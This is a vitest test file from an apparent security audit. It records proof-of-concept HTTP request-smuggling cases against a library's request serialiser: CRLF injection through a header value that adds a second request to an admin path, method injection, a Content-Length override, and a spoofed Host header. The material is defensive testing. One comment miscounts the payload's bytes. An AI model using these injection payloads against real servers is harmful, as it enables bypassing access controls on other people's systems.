/**
 * Proof-of-concept: what the serialised request actually looks like on the wire today.
 *
 * These tests assert the *current, vulnerable* behaviour so the exploitability of
 * SY-01 / SR-01 / SR-06 is recorded concretely. Delete this file once the fixes land;
 * `audit_http_layer.test.ts` holds the assertions that should survive.
 */
import { describe, it, expect } from 'vitest';
import { SyHeaders } from '../src/headers.js';
import { serializeHttpRequest } from '../src/http.js';

const dec = (u8: Uint8Array) => new TextDecoder('latin1').decode(u8);
const enc = (s: string) => new TextEncoder().encode(s);
const URL_ = new URL('https://victim.example/');

describe('[AUDIT PoC] request injection via unvalidated headers (current behaviour)', () => {
  it('PoC-1 a CRLF in a header value smuggles a whole second request', () => {
    const h = new SyHeaders();
    // An application forwarding a semi-trusted value into a header, e.g. a filename,
    // a locale, or a user-supplied API key.
    h.set(
      'x-request-id',
      'abc\r\n' +
        'X-Forwarded-For: 127.0.0.1\r\n' +
        'Content-Length: 0\r\n' +
        '\r\n' +
        'GET /internal/admin HTTP/1.1\r\n' +
        'Host: victim.example\r\n' +
        'X-Ignore: '
    );

    const wire = dec(serializeHttpRequest('GET', URL_, h));

    // Two request lines reach the target inside one authenticated TLS session.
    const requestLines = wire.split('\r\n').filter((l) => / HTTP\/1\.1$/.test(l));
    expect(requestLines.length).toBe(2);
    expect(requestLines[1]).toBe('GET /internal/admin HTTP/1.1');
    // And an attacker-chosen trust header was injected into the first one.
    expect(wire).toContain('X-Forwarded-For: 127.0.0.1');
  });

  it('PoC-2 the request method is injectable', () => {
    const wire = dec(
      serializeHttpRequest(
        'GET /a HTTP/1.1\r\nHost: victim.example\r\nX-Evil: 1\r\nGET',
        URL_,
        new SyHeaders()
      )
    );
    expect(wire.startsWith('GET /A HTTP/1.1\r\n')).toBe(true);
    expect(wire).toContain('X-EVIL: 1');
  });

  it('PoC-3 a caller-supplied Content-Length overrides the real body length', () => {
    const h = new SyHeaders();
    h.set('content-length', '5');
    const wire = dec(
      serializeHttpRequest('POST', URL_, h, enc('helloGET /admin HTTP/1.1\r\nHost: v\r\n\r\n'))
    );
    // Declared 5, sent 42: the remaining 37 bytes are parsed as a pipelined request.
    expect(wire).toContain('content-length: 5');
    expect(wire.endsWith('GET /admin HTTP/1.1\r\nHost: v\r\n\r\n')).toBe(true);
  });

  it('PoC-4 a caller-supplied Host diverges from the certificate-validated hostname', () => {
    const h = new SyHeaders();
    h.set('host', 'admin.internal');
    const wire = dec(serializeHttpRequest('GET', URL_, h));
    // TLS authenticated victim.example; the target sees Host: admin.internal.
    expect(wire).toContain('host: admin.internal');
    expect(wire).not.toContain('Host: victim.example');
  });
});
